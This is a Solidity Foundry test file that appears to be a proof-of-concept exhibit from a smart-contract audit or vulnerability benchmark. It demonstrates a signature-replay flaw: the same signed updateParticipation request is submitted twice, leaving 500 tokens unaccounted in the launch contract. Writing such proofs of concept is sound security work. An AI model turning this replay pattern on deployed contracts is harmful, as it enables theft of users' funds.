// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_212_L02_r1 is ExhibitHarness {
    bytes32 constant NEW_ID = "newParticipationId";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _participate();
        _replayUpdate();

        uint256 contractBal = currency.balanceOf(address(launch));
        ParticipationInfo memory newInfo = launch.getParticipationInfo(NEW_ID);

        assertEq(contractBal, 1000e18, "contract balance");
        assertEq(newInfo.currencyAmount, 500e18, "recorded amount");
        assertEq(contractBal - newInfo.currencyAmount, 500e18, "unaccounted funds");
        assertEq(currency.balanceOf(user1), 1000e18, "user1 balance");
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _replayUpdate() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_ID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        launch.updateParticipation(req, sig);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
